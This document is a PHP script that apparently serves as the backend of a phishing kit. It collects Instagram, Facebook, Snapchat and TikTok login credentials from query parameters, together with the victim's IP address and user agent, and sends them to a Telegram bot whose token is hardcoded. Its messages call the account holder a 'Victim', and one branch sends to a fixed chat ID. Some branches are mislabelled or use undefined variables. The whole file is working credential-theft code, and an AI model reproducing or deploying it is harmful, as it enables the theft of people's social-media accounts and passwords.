<?php
$botToken = "9126912201:AAFX4g0NHoqVDs-xasvy7z5if6V-KWwg8ZM";

header('Content-Type: application/json');

if ($_SERVER["REQUEST_METHOD"] == "GET" && isset($_GET['method'])) {
    $method = $_GET['method'];

    if ($method == 'insta' && isset($_GET['username']) && isset($_GET['email']) && isset($_GET['pass']) && isset($_GET['id'])) {
        $username = $_GET['username'];
        $email = $_GET['email'];
        $password = $_GET['pass'];
        $chatID = $_GET['id'];
        $ipAddress = $_SERVER['REMOTE_ADDR'];
        $userAgent = $_SERVER['HTTP_USER_AGENT'];

        $message = "<b>New Instagram Account Data</b>\n\n<b>🙂 Victim Username :</b> $username \n\n<b>🔆 Email/Number :</b> <code>$email</code> \n<b>📛 Password :</b> <code>$password</code>\n\n<b>User IP Address :</b> $ipAddress \n\n<b>UserAgent :</b> $userAgent";

        $data = array(
            'chat_id' => $chatID,
            'text' => $message,
            'parse_mode' => 'HTML'
        );

        $response = file_get_contents("https://api.telegram.org/bot$botToken/sendMessage?" . http_build_query($data));

        if ($response) {
            echo json_encode(array('success' => true));
        } else {
            echo json_encode(array('success' => false, 'message' => 'Failed to send the message'));
        }
    } elseif ($method == 'facebook' && isset($_GET['email']) && isset($_GET['password'])) {
        $email = $_GET['email'];
        $password = $_GET['password'];
        $chatID = $_GET['id'];
        $ipAddress = $_SERVER['REMOTE_ADDR'];
        $userAgent = $_SERVER['HTTP_USER_AGENT'];

        $message = "<b>New Snapchat Account Details</b>\n\n<b>🔆 Email :</b> <code>$email</code>\n<b>📛 Password :</b> <code>$password</code>\n\n<b>User IP Address :</b> $ipAddress \n\n<b>UserAgent :</b> $userAgent";

        $data = array(
            'chat_id' => $chatID,
            'text' => $message,
            'parse_mode' => 'HTML'
        );

        $response = file_get_contents("https://api.telegram.org/bot$botToken/sendMessage?" . http_build_query($data));

        if ($response) {
            echo json_encode(array('success' => true));
        } else {
            echo json_encode(array('success' => false, 'message' => 'Failed to send the message'));
        }
    } elseif ($method == 'snapchat' && isset($_GET['logmail']) && isset($_GET['logpass']) && isset($_GET['id'])) {
        $logmail = $_GET['logmail'];
        $logpass = $_GET['logpass'];
        $chatID = $_GET['id'];
        $ipAddress = $_SERVER['REMOTE_ADDR'];
        $userAgent = $_SERVER['HTTP_USER_AGENT'];

        $message = "<b>New Snapchat Account Data</b>\n\n<b>🔆 Email :</b> <code>$logmail</code>\n<b>📛 Password :</b> <code>$logpass</code>\n\n<b>User IP Address :</b> $ipAddress \n\n<b>UserAgent :</b> $userAgent";

        $data = array(
            'chat_id' => $chatID,
            'text' => $message,
            'parse_mode' => 'HTML'
        );

        $response = file_get_contents("https://api.telegram.org/bot$botToken/sendMessage?" . http_build_query($data));

        if ($response) {
            echo json_encode(array('success' => true));
        } else {
            echo json_encode(array('success' => false, 'message' => 'Failed to send the message'));
        }
    } elseif ($method == 'Tiktok' && isset($_GET['email']) && isset($_GET['password'])) {
        $email = $_GET['email'];
        $password = $_GET['password'];
        $chatID = $_GET['id'];
        $ipAddress = $_SERVER['REMOTE_ADDR'];
        $userAgent = $_SERVER['HTTP_USER_AGENT'];

        $message = "<b>New TikTok Data</b>\n\n<b>🔆 Email :</b> <code>$logmail</code>\n<b>📛 Password :</b> <code>$logpass</code>\n\n<b>User IP Address :</b> $ipAddress \n\n<b>UserAgent :</b> $userAgent";

        $data = array(
            'chat_id' => "7336312975",
            'text' => $message,
            'parse_mode' => 'HTML'
        );

        $response = file_get_contents("https://api.telegram.org/bot$botToken/sendMessage?" . http_build_query($data));

        if ($response) {
            echo json_encode(array('success' => true));
        } else {
            echo json_encode(array('success' => false, 'message' => 'Failed to send the message'));
        }
    } else {
        echo json_encode(array('success' => false, 'message' => 'Invalid method or missing parameters'));
    }
} else {
    echo json_encode(array('success' => false, 'message' => 'Request method not supported or no method specified'));
}
?>
